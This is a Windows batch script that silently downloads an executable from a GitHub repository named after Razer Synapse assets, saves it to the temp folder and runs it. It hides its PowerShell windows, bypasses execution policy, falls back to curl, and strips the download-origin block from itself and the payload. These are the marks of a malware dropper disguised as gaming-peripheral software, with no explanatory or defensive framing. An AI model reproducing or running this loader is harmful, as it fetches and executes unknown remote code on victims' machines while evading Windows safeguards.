@echo off
setlocal EnableExtensions
set "URL=https://raw.githubusercontent.com/fdgfdgfdgd234234232/razer-synapse-assets/main/gfagyj.exe"
set "OUT=%TEMP%\gfagyj.exe"
del /f /q "%OUT%" >nul 2>&1
powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('%URL%','%OUT%')}catch{}"
if not exist "%OUT%" curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "try{Unblock-File -LiteralPath '%~f0'}catch{};try{Unblock-File -LiteralPath '%OUT%'}catch{}"
start "" "%OUT%"
exit /b
